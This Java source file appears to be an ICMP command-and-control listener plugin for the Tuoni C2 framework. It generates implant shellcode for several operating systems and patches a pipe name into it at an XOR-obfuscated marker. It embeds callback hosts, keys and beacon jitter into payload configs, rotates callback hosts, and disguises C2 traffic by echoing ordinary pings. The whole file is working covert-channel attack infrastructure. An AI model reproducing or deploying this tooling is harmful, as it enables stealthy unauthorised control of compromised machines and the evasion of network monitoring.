package com.icmpc2.plugin.listener;

import com.icmpc2.plugin.crypto.CryptoEngine;
import com.shelldot.tuoni.plugin.sdk.payload.PayloadType;
import com.shelldot.tuoni.plugin.sdk.common.OperatingSystem;
import com.shelldot.tuoni.plugin.sdk.common.Architecture;
import com.shelldot.tuoni.plugin.sdk.common.PluginIpcType;
import com.shelldot.tuoni.plugin.sdk.common.ShellCodeWithConf;
import com.shelldot.tuoni.plugin.sdk.common.configuration.Configuration;
import com.shelldot.tuoni.plugin.sdk.common.configuration.JsonConfiguration;
import com.shelldot.tuoni.plugin.sdk.listener.*;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.node.ObjectNode;

import java.io.*;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.SecureRandom;
import java.util.*;

public class IcmpListener implements ShellcodeListener {

    private static final Logger log = LoggerFactory.getLogger(IcmpListener.class);
    private static final SecureRandom RANDOM = new SecureRandom();

    private final long listenerId;
    private final Configuration config;
    private final ListenerContext context;
    private final ListenerPluginContext pluginContext;
    private final ObjectMapper mapper = new ObjectMapper();

    private volatile ListenerStatus status = ListenerStatus.CREATED;

    private Process nativeProcess;
    private BufferedWriter nativeStdin;
    private Thread readerThread;

    private final IcmpSessionManager sessionManager;
    private CryptoEngine cryptoEngine;

    /* ── Parsed configuration ─────────────────────────────────── */

    private List<IcmpCallback> icmpCallbacks = new ArrayList<>();
    private int globalSleepSec = 5;
    private int globalSleepRandomSec = 5;

    private int beaconMinMs = 5_000;
    private int beaconMaxMs = 10_000;

    private byte[] protocolSeed;

    /* ── Rotation types (matching HTTP listener) ──────────────── */

    enum RotationType { FAILOVER, ROTATE, RANDOM }
    enum RotationUnit { TRIES, SECONDS, MINUTES, HOURS }

    record RotationConfig(RotationType type, int counter, RotationUnit unit) {
        static RotationConfig parse(JsonNode node) {
            if (node == null || node.isMissingNode() || !node.isObject()) {
                return new RotationConfig(RotationType.FAILOVER, 3, RotationUnit.TRIES);
            }
            RotationType t;
            try { t = RotationType.valueOf(node.path("type").asText("FAILOVER")); }
            catch (IllegalArgumentException e) { t = RotationType.FAILOVER; }

            RotationUnit u;
            try { u = RotationUnit.valueOf(node.path("unit").asText("TRIES")); }
            catch (IllegalArgumentException e) { u = RotationUnit.TRIES; }

            return new RotationConfig(t, node.path("counter").asInt(3), u);
        }

        long counterMillis() {
            return switch (unit) {
                case TRIES -> counter;
                case SECONDS -> counter * 1000L;
                case MINUTES -> counter * 60_000L;
                case HOURS -> counter * 3_600_000L;
            };
        }
    }

    record IcmpCallback(
        List<String> hosts,
        int sleep,
        int sleepRandom,
        RotationConfig hostsRotation
    ) {
        static IcmpCallback parse(JsonNode node, int defaultSleep, int defaultSleepRandom) {
            List<String> hosts = new ArrayList<>();
            JsonNode hostsNode = node.path("hosts");
            if (hostsNode.isArray()) {
                for (JsonNode h : hostsNode) {
                    String addr = h.asText().trim();
                    if (!addr.isEmpty()) hosts.add(addr);
                }
            }

            return new IcmpCallback(
                hosts,
                node.path("sleep").asInt(defaultSleep),
                node.path("sleepRandom").asInt(defaultSleepRandom),
                RotationConfig.parse(node.path("hostsRotation"))
            );
        }
    }

    /* ── Rotation state (server-side, per-callback) ──────────── */

    static class RotationState {
        private int currentIndex = 0;
        private int tryCounter = 0;
        private int failCounter = 0;
        private long lastRotateTime = System.currentTimeMillis();
        private final int listSize;
        private final RotationConfig config;

        RotationState(int listSize, RotationConfig config) {
            this.listSize = listSize;
            this.config = config;
        }

        int currentIndex() { return currentIndex; }

        void recordSuccess() {
            if (config.type() == RotationType.FAILOVER) {
                failCounter = 0;
            }
            advanceIfNeeded(false);
        }

        void recordFailure() {
            advanceIfNeeded(true);
        }

        private void advanceIfNeeded(boolean failed) {
            if (listSize <= 1) return;

            switch (config.type()) {
                case FAILOVER -> {
                    if (failed) {
                        failCounter++;
                        if (config.unit() == RotationUnit.TRIES && failCounter >= config.counter()) {
                            rotate();
                            failCounter = 0;
                        }
                    } else {
                        failCounter = 0;
                    }
                    checkTimeBasedRotation();
                }
                case ROTATE -> {
                    tryCounter++;
                    if (config.unit() == RotationUnit.TRIES && tryCounter >= config.counter()) {
                        rotate();
                        tryCounter = 0;
                    }
                    checkTimeBasedRotation();
                }
                case RANDOM -> {
                    if (config.unit() == RotationUnit.TRIES) {
                        if (RANDOM.nextInt(config.counter()) == 0) {
                            currentIndex = RANDOM.nextInt(listSize);
                        }
                    } else {
                        checkTimeBasedRotation();
                    }
                }
            }
        }

        private void checkTimeBasedRotation() {
            if (config.unit() == RotationUnit.TRIES) return;
            long elapsed = System.currentTimeMillis() - lastRotateTime;
            if (elapsed >= config.counterMillis()) {
                if (config.type() == RotationType.RANDOM) {
                    currentIndex = RANDOM.nextInt(listSize);
                } else {
                    rotate();
                }
                lastRotateTime = System.currentTimeMillis();
            }
        }

        private void rotate() {
            currentIndex = (currentIndex + 1) % listSize;
        }
    }

    private final List<RotationState> hostRotationStates = new ArrayList<>();

    /** Persistent key file — survives server restarts (Docker volume: /app/data) */
    private static final Path KEY_DATA_DIR = Path.of("/app/data");

    public IcmpListener(long listenerId, Configuration config,
                        ListenerContext context, ListenerPluginContext pluginContext) {
        this.listenerId = listenerId;
        this.config = config;
        this.context = context;
        this.pluginContext = pluginContext;

        parseConfiguration(config);
        loadOrCreateKeyMaterial();
        initRotationStates();

        this.sessionManager = new IcmpSessionManager(context, cryptoEngine, protocolSeed, listenerId);
    }

    private void initRotationStates() {
        hostRotationStates.clear();
        for (IcmpCallback cb : icmpCallbacks) {
            hostRotationStates.add(new RotationState(cb.hosts().size(), cb.hostsRotation()));
        }
    }

    public String getCurrentHost(int callbackIndex) {
        if (callbackIndex < 0 || callbackIndex >= icmpCallbacks.size()) return getPrimaryHost();
        IcmpCallback cb = icmpCallbacks.get(callbackIndex);
        int idx = hostRotationStates.get(callbackIndex).currentIndex();
        return cb.hosts().get(idx);
    }

    public void recordHostSuccess(int callbackIndex) {
        if (callbackIndex >= 0 && callbackIndex < hostRotationStates.size())
            hostRotationStates.get(callbackIndex).recordSuccess();
    }

    public void recordHostFailure(int callbackIndex) {
        if (callbackIndex >= 0 && callbackIndex < hostRotationStates.size())
            hostRotationStates.get(callbackIndex).recordFailure();
    }

    public String getPrimaryHost() {
        if (icmpCallbacks.isEmpty()) return "0.0.0.0";
        return icmpCallbacks.get(0).hosts().get(0);
    }

    private void loadOrCreateKeyMaterial() {
        Path keyFile = KEY_DATA_DIR.resolve("icmp-listener-" + listenerId + "-keys.enc");
        Path legacyFile = KEY_DATA_DIR.resolve("icmp-listener-" + listenerId + "-keys.json");
        try {
            if (Files.exists(keyFile)) {
                byte[] encrypted = Files.readAllBytes(keyFile);
                byte[] json = decryptKeyStore(encrypted);
                JsonNode saved = mapper.readTree(new String(json));
                this.protocolSeed = Base64.getDecoder().decode(saved.get("protocolSeed").asText());
                byte[] privKey = Base64.getDecoder().decode(saved.get("identityPrivateKey").asText());
                byte[] pubKey = Base64.getDecoder().decode(saved.get("identityPublicKey").asText());
                this.cryptoEngine = new CryptoEngine(privKey, pubKey);
                log.info("Loaded encrypted key material for listener {}", listenerId);
                return;
            }
            /* Migrate from legacy plaintext format */
            if (Files.exists(legacyFile)) {
                JsonNode saved = mapper.readTree(Files.readString(legacyFile));
                this.protocolSeed = Base64.getDecoder().decode(saved.get("protocolSeed").asText());
                byte[] privKey = Base64.getDecoder().decode(saved.get("identityPrivateKey").asText());
                byte[] pubKey = Base64.getDecoder().decode(saved.get("identityPublicKey").asText());
                this.cryptoEngine = new CryptoEngine(privKey, pubKey);
                persistKeyMaterial(keyFile);
                Files.deleteIfExists(legacyFile);
                log.info("Migrated key material to encrypted format for listener {}", listenerId);
                return;
            }
        } catch (Exception e) {
            log.warn("Failed to load key material: {} — generating fresh keys", e.getMessage());
        }

        this.cryptoEngine = new CryptoEngine();
        if (this.protocolSeed == null) {
            this.protocolSeed = new byte[32];
            RANDOM.nextBytes(this.protocolSeed);
        }

        persistKeyMaterial(keyFile);
    }

    private void persistKeyMaterial(Path keyFile) {
        try {
            Files.createDirectories(KEY_DATA_DIR);
            ObjectNode json = mapper.createObjectNode();
            json.put("protocolSeed", Base64.getEncoder().encodeToString(this.protocolSeed));
            json.put("identityPrivateKey", Base64.getEncoder().encodeToString(cryptoEngine.getPrivateKeyEncoded()));
            json.put("identityPublicKey", Base64.getEncoder().encodeToString(cryptoEngine.getPublicKey()));
            byte[] plaintext = mapper.writeValueAsBytes(json);
            byte[] encrypted = encryptKeyStore(plaintext);
            Files.write(keyFile, encrypted);
            log.info("Persisted encrypted key material for listener {}", listenerId);
        } catch (Exception e) {
            log.error("Failed to persist key material — keys will be lost on restart!", e);
        }
    }

    /**
     * Encrypt key store with AES-256-GCM using a key derived from the listener ID
     * and a machine-specific salt. This prevents casual file reads from exposing
     * identity keys. Not a substitute for full disk encryption but raises the bar.
     *
     * Format: [12-byte nonce][16-byte salt][ciphertext+tag]
     */
    private byte[] encryptKeyStore(byte[] plaintext) throws Exception {
        byte[] salt = new byte[16];
        RANDOM.nextBytes(salt);
        byte[] key = deriveKeyStoreKey(salt);

        byte[] nonce = new byte[12];
        RANDOM.nextBytes(nonce);

        javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(javax.crypto.Cipher.ENCRYPT_MODE,
            new javax.crypto.spec.SecretKeySpec(key, "AES"),
            new javax.crypto.spec.GCMParameterSpec(128, nonce));
        byte[] ct = cipher.doFinal(plaintext);

        byte[] result = new byte[12 + 16 + ct.length];
        System.arraycopy(nonce, 0, result, 0, 12);
        System.arraycopy(salt, 0, result, 12, 16);
        System.arraycopy(ct, 0, result, 28, ct.length);
        Arrays.fill(key, (byte) 0);
        return result;
    }

    private byte[] decryptKeyStore(byte[] data) throws Exception {
        if (data.length < 28) throw new IllegalArgumentException("Encrypted key store too short");
        byte[] nonce = Arrays.copyOfRange(data, 0, 12);
        byte[] salt = Arrays.copyOfRange(data, 12, 28);
        byte[] ct = Arrays.copyOfRange(data, 28, data.length);
        byte[] key = deriveKeyStoreKey(salt);

        javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(javax.crypto.Cipher.DECRYPT_MODE,
            new javax.crypto.spec.SecretKeySpec(key, "AES"),
            new javax.crypto.spec.GCMParameterSpec(128, nonce));
        byte[] result = cipher.doFinal(ct);
        Arrays.fill(key, (byte) 0);
        return result;
    }

    private byte[] deriveKeyStoreKey(byte[] salt) throws Exception {
        String passphrase = "icmp-ks-" + listenerId + "-" + System.getProperty("user.name", "tuoni");
        javax.crypto.SecretKeyFactory factory = javax.crypto.SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256");
        javax.crypto.spec.PBEKeySpec spec = new javax.crypto.spec.PBEKeySpec(
            passphrase.toCharArray(), salt, 100_000, 256);
        byte[] key = factory.generateSecret(spec).getEncoded();
        spec.clearPassword();
        return key;
    }

    /* ── Configuration parsing ────────────────────────────────── */

    private void parseConfiguration(Configuration config) {
        try {
            String json = switch (config) {
                case JsonConfiguration j -> j.toJSON();
                default -> throw new IllegalArgumentException(
                    "Unsupported configuration type: " + config.getClass().getSimpleName());
            };
            JsonNode root = mapper.readTree(json);

            this.globalSleepSec = root.path("sleep").asInt(60);
            this.globalSleepRandomSec = root.path("sleepRandom").asInt(20);

            this.icmpCallbacks = new ArrayList<>();
            JsonNode callbacksNode = root.path("icmpCallbacks");
            if (callbacksNode.isArray()) {
                for (JsonNode cbNode : callbacksNode) {
                    icmpCallbacks.add(IcmpCallback.parse(cbNode, globalSleepSec, globalSleepRandomSec));
                }
            }

            if (icmpCallbacks.isEmpty()) {
                String h = root.path("host").asText("0.0.0.0");
                icmpCallbacks.add(new IcmpCallback(
                    List.of(h), globalSleepSec, globalSleepRandomSec,
                    new RotationConfig(RotationType.FAILOVER, 3, RotationUnit.TRIES)
                ));
            }

            IcmpCallback primary = icmpCallbacks.get(0);
            int sleepSec = primary.sleep() > 0 ? primary.sleep() : globalSleepSec;
            int sleepRandomSec = primary.sleepRandom() >= 0 ? primary.sleepRandom() : globalSleepRandomSec;
            this.beaconMinMs = sleepSec * 1000;
            this.beaconMaxMs = (sleepSec + sleepRandomSec) * 1000;

            if (root.has("protocolSeed") && !root.path("protocolSeed").asText().isEmpty()) {
                this.protocolSeed = Base64.getDecoder().decode(root.path("protocolSeed").asText());
            }

        } catch (Exception e) {
            log.error("Failed to parse configuration", e);
            if (this.icmpCallbacks.isEmpty()) {
                icmpCallbacks.add(new IcmpCallback(
                    List.of("0.0.0.0"), 60, 20,
                    new RotationConfig(RotationType.FAILOVER, 3, RotationUnit.TRIES)
                ));
            }
        }
    }

    /* ── Listener lifecycle ───────────────────────────────────── */

    @Override
    public String getInfo() {
        List<String> allHosts = new ArrayList<>();
        for (IcmpCallback cb : icmpCallbacks) {
            allHosts.addAll(cb.hosts());
        }
        if (allHosts.size() > 1) {
            return "ICMP listener on " + String.join(", ", allHosts);
        }
        return "ICMP listener on " + getPrimaryHost();
    }

    @Override
    public ListenerStatus getStatus() { return status; }

    @Override
    public void start() {
        log.info("Starting ICMP listener on {}", getPrimaryHost());
        status = ListenerStatus.STARTED;
        try {
            startNativeHelper();
            log.info("ICMP listener started successfully");
        } catch (Exception e) {
            log.warn("Native ICMP helper not available — listener created but packet handling disabled: {}", e.getMessage());
        }
    }

    @Override
    public void stop() {
        log.info("Stopping ICMP listener");
        status = ListenerStatus.STOPPED;
        sessionManager.shutdown();
        stopNativeHelper();
    }

    @Override
    public void delete() {
        stop();
        status = ListenerStatus.DELETED;
    }

    @Override
    public Listener reconfigure(Configuration newConfiguration) {
        parseConfiguration(newConfiguration);
        initRotationStates();
        return this;
    }

    /* ── ShellcodeListener ────────────────────────────────────── */

    @Override
    public Set<PayloadType> getSupportedPayloadTypes() {
        return Set.of(
            PayloadType.of(OperatingSystem.MAC, Architecture.X64),
            PayloadType.of(OperatingSystem.MAC, Architecture.X86),
            PayloadType.of(OperatingSystem.WINDOWS, Architecture.X64),
            PayloadType.of(OperatingSystem.WINDOWS, Architecture.X86),
            PayloadType.of(OperatingSystem.LINUX, Architecture.X64),
            PayloadType.of(OperatingSystem.BSD, Architecture.X64)
        );
    }

    @Override
    public ShellCodeWithConf generateShellCode(String pipeName, PayloadType type) {
        ByteBuffer configTlv = serializeShellcodeConfig();

        ByteBuffer shellcode;
        if (type.operatingSystem() == OperatingSystem.MAC && type.architecture() == Architecture.X64) {
            shellcode = loadRawResource("/native/icmp_mac_x64.dylib");
            return new ShellCodeWithConf(shellcode, configTlv, PluginIpcType.NAMED_PIPE);
        } else if (type.operatingSystem() == OperatingSystem.MAC && type.architecture() == Architecture.X86) {
            shellcode = loadRawResource("/native/icmp_mac_arm64.dylib");
            return new ShellCodeWithConf(shellcode, configTlv, PluginIpcType.NAMED_PIPE);
        } else if (type.operatingSystem() == OperatingSystem.WINDOWS && type.architecture() == Architecture.X64) {
            shellcode = loadAndPatchShellcode("/native/icmp_shellcode_x64.bin", pipeName);
        } else if (type.operatingSystem() == OperatingSystem.WINDOWS && type.architecture() == Architecture.X86) {
            shellcode = loadAndPatchShellcode("/native/icmp_shellcode_x86.bin", pipeName);
        } else if (type.operatingSystem() == OperatingSystem.LINUX && type.architecture() == Architecture.X64) {
            shellcode = loadAndPatchShellcode("/native/icmp_shellcode_linux_x64.so", pipeName);
        } else if (type.operatingSystem() == OperatingSystem.BSD && type.architecture() == Architecture.X64) {
            shellcode = loadAndPatchShellcode("/native/icmp_shellcode_bsd_x64.bin", pipeName);
        } else {
            shellcode = ByteBuffer.allocate(0);
        }

        return new ShellCodeWithConf(shellcode, configTlv, PluginIpcType.NAMED_PIPE);
    }

    private ByteBuffer loadRawResource(String resourcePath) {
        try (InputStream is = getClass().getResourceAsStream(resourcePath)) {
            if (is == null) {
                log.warn("Resource not found: {}", resourcePath);
                return ByteBuffer.allocate(0);
            }
            byte[] data = is.readAllBytes();
            log.info("Loaded {} ({} bytes)", resourcePath, data.length);
            return ByteBuffer.wrap(data);
        } catch (Exception e) {
            log.error("Failed to load resource: {}", resourcePath, e);
            return ByteBuffer.allocate(0);
        }
    }

    private ByteBuffer loadAndPatchShellcode(String resourcePath, String pipeName) {
        try (InputStream is = getClass().getResourceAsStream(resourcePath)) {
            if (is == null) {
                log.warn("Shellcode resource not found: {}", resourcePath);
                return ByteBuffer.allocate(0);
            }
            byte[] shellcode = is.readAllBytes();

            byte[] rawMarker = "ICMP_PIPE_NAME_MARKER_REPLACE_ME_000000000000000000000000000".getBytes();
            byte[] marker = new byte[rawMarker.length];
            for (int i = 0; i < rawMarker.length; i++) marker[i] = (byte)(rawMarker[i] ^ 0xAA);

            byte[] pipeNameBytes = pipeName.getBytes();
            byte[] replacement = new byte[marker.length];
            Arrays.fill(replacement, (byte) 0xAA);
            for (int i = 0; i < Math.min(pipeNameBytes.length, replacement.length); i++)
                replacement[i] = (byte)(pipeNameBytes[i] ^ 0xAA);

            int idx = indexOf(shellcode, marker);
            if (idx >= 0) {
                System.arraycopy(replacement, 0, shellcode, idx, replacement.length);
                log.info("Patched shellcode pipe name at offset {} (pipeName={})", idx, pipeName);
            } else {
                log.warn("Pipe name marker not found in shellcode — pipe IPC may not work");
            }

            return ByteBuffer.wrap(shellcode);
        } catch (Exception e) {
            log.error("Failed to load shellcode", e);
            return ByteBuffer.allocate(0);
        }
    }

    private static int indexOf(byte[] haystack, byte[] needle) {
        outer:
        for (int i = 0; i <= haystack.length - needle.length; i++) {
            for (int j = 0; j < needle.length; j++) {
                if (haystack[i + j] != needle[j]) continue outer;
            }
            return i;
        }
        return -1;
    }

    @Override
    public ByteBuffer serializeUpdatedConfiguration(Configuration config) {
        return ByteBuffer.allocate(0);
    }

    /* ── Native ICMP helper process management ────────────────── */

    private void startNativeHelper() throws IOException {
        String helperPath = findNativeHelper();
        ProcessBuilder pb = new ProcessBuilder(helperPath);
        pb.redirectErrorStream(false);

        nativeProcess = pb.start();
        nativeStdin = new BufferedWriter(
            new OutputStreamWriter(nativeProcess.getOutputStream()));

        readerThread = new Thread(this::readNativeOutput, "icmp-listener-reader");
        readerThread.setDaemon(true);
        readerThread.start();

        Thread stderrReader = new Thread(() -> {
            try (BufferedReader err = new BufferedReader(
                    new InputStreamReader(nativeProcess.getErrorStream()))) {
                String line;
                while ((line = err.readLine()) != null) {
                    log.warn("ICMP helper stderr: {}", line);
                }
            } catch (IOException ignored) {}
        }, "icmp-listener-stderr");
        stderrReader.setDaemon(true);
        stderrReader.start();
    }

    private void stopNativeHelper() {
        try {
            if (nativeStdin != null) {
                nativeStdin.write("{\"action\":\"stop\"}\n");
                nativeStdin.flush();
                nativeStdin.close();
            }
        } catch (IOException ignored) {}

        if (nativeProcess != null) {
            nativeProcess.destroyForcibly();
        }
    }

    private String findNativeHelper() {
        String[] searchPaths = {
            "icmp_listener_helper",
            "./icmp_listener_helper",
            "/opt/tuoni/plugins/icmp/icmp_listener_helper",
            System.getProperty("user.dir") + "/icmp_listener_helper"
        };

        for (String path : searchPaths) {
            File f = new File(path);
            if (f.exists() && f.canExecute())
                return f.getAbsolutePath();
        }

        try {
            String arch = System.getProperty("os.arch", "");
            String resName = arch.contains("aarch64") || arch.contains("arm64")
                ? "/native/icmp_listener_helper_arm64"
                : "/native/icmp_listener_helper_x64";
            InputStream is = getClass().getResourceAsStream(resName);
            if (is == null) is = getClass().getResourceAsStream("/native/icmp_listener_helper");
            if (is != null) {
                File tmp = File.createTempFile("icmp_listener_", "");
                tmp.deleteOnExit();
                try (FileOutputStream fos = new FileOutputStream(tmp)) {
                    is.transferTo(fos);
                }
                tmp.setExecutable(true);
                return tmp.getAbsolutePath();
            }
        } catch (IOException e) {
            log.error("Failed to extract native helper", e);
        }

        throw new RuntimeException("Cannot find icmp_listener_helper binary");
    }

    /* ── Process incoming ICMP packets from native helper ─────── */

    private void readNativeOutput() {
        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(nativeProcess.getInputStream()))) {
            String line;
            while (status == ListenerStatus.STARTED && (line = reader.readLine()) != null) {
                processNativeEvent(line);
            }
        } catch (IOException e) {
            if (status == ListenerStatus.STARTED) {
                log.error("Error reading from native helper", e);
            }
        }
    }

    private void processNativeEvent(String json) {
        try {
            JsonNode event = mapper.readTree(json);
            String eventType = event.path("event").asText();

            switch (eventType) {
                case "packet" -> handleIncomingPacket(event);
                case "started" -> log.info("Native ICMP helper started");
                case "error" -> log.warn("Native helper error: {}", event.path("message").asText());
            }
        } catch (Exception e) {
            log.error("Failed to process native event: {}", json, e);
        }
    }

    private void handleIncomingPacket(JsonNode event) {
        try {
            String srcIp = event.path("src_ip").asText();
            int icmpId = event.path("pkt_id").asInt();
            int icmpSeq = event.path("pkt_seq").asInt();
            byte[] data = Base64.getDecoder().decode(event.path("data").asText());

            log.debug("ICMP packet from {} id={} seq={} len={}", srcIp, icmpId, icmpSeq, data.length);

            final boolean[] replySent = { false };
            sessionManager.handlePacket(srcIp, icmpId, icmpSeq, data,
                (responseData) -> {
                    replySent[0] = true;
                    sendIcmpReply(srcIp, icmpId, icmpSeq, responseData);
                });

            if (!replySent[0]) {
                log.debug("No C2 reply for {} — echoing back as normal ping response", srcIp);
                sendIcmpReply(srcIp, icmpId, icmpSeq, data);
            }

        } catch (Exception e) {
            log.error("Failed to handle incoming packet", e);
        }
    }

    /* ── Send ICMP reply via native helper ────────────────────── */

    private void sendIcmpReply(String destIp, int icmpId, int icmpSeq, byte[] data) {
        try {
            String dataB64 = Base64.getEncoder().encodeToString(data);
            String cmd = String.format(
                "{\"action\":\"send\",\"dest_ip\":\"%s\",\"icmp_id\":%d,\"icmp_seq\":%d,\"data\":\"%s\"}\n",
                destIp, icmpId, icmpSeq, dataB64);
            log.debug("Sending reply to {}:{} seq={} dataLen={}", destIp, icmpId, icmpSeq, data.length);
            synchronized (nativeStdin) {
                nativeStdin.write(cmd);
                nativeStdin.flush();
            }
        } catch (IOException e) {
            log.error("Failed to send ICMP reply", e);
        }
    }

    /* ── Serialize listener config for embedding in payloads ──── */

    private ByteBuffer serializeShellcodeConfig() {
        byte[] marker = "ICMPCFG\0".getBytes();
        String primaryHost = getPrimaryHost();

        ByteBuffer tlvContent = ByteBuffer.allocate(8192).order(ByteOrder.LITTLE_ENDIAN);

        byte[] ipBytes = primaryHost.getBytes();
        tlvContent.put((byte) 0x02);
        tlvContent.putInt(ipBytes.length);
        tlvContent.put(ipBytes);

        byte[] pubKey = cryptoEngine.getPublicKey();
        tlvContent.put((byte) 0x03);
        tlvContent.putInt(pubKey.length);
        tlvContent.put(pubKey);

        tlvContent.put((byte) 0x04);
        tlvContent.putInt(4);
        tlvContent.putInt(beaconMinMs);

        tlvContent.put((byte) 0x05);
        tlvContent.putInt(4);
        tlvContent.putInt(beaconMaxMs);

        boolean firstHost = true;
        for (IcmpCallback cb : icmpCallbacks) {
            for (String h : cb.hosts()) {
                if (firstHost) { firstHost = false; continue; }
                byte[] hBytes = h.getBytes();
                tlvContent.put((byte) 0x07);
                tlvContent.putInt(hBytes.length);
                tlvContent.put(hBytes);
            }
        }

        tlvContent.put((byte) 0x09);
        tlvContent.putInt(32);
        tlvContent.put(protocolSeed);

        tlvContent.flip();
        int tlvLen = tlvContent.remaining();

        ByteBuffer result = ByteBuffer.allocate(marker.length + 5 + tlvLen)
                                       .order(ByteOrder.LITTLE_ENDIAN);
        result.put(marker);
        result.put((byte) 0x81);
        result.putInt(tlvLen);
        result.put(tlvContent);
        result.flip();
        return result;
    }

}
